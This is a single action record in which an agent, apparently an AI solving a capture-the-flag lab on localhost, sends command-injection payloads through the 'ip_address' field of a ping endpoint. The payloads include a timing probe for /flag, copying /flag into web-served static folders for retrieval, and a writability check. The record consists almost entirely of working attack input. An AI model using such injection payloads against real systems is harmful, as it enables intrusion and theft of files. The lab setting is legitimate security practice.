# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"ip_address":"{{params(payload)}}"},"fuzztag":true,"max-requests":3,"method":"POST","timeout":20,"url":"http://127.0.0.1:32835/ping","variables":{"payload":["127.0.0.1; if [ -f /flag ]; then sleep 4; fi","127.0.0.1; cp /flag app/static/flag.txt 2\u003e/dev/null; cp /flag static/flag.txt 2\u003e/dev/null; cp /flag app/flag.txt 2\u003e/dev/null; true","127.0.0.1; if [ -w app/static ] || [ -w static ]; then sleep 4; fi"]}},"identifier":"copy_flag_to_static"}
```

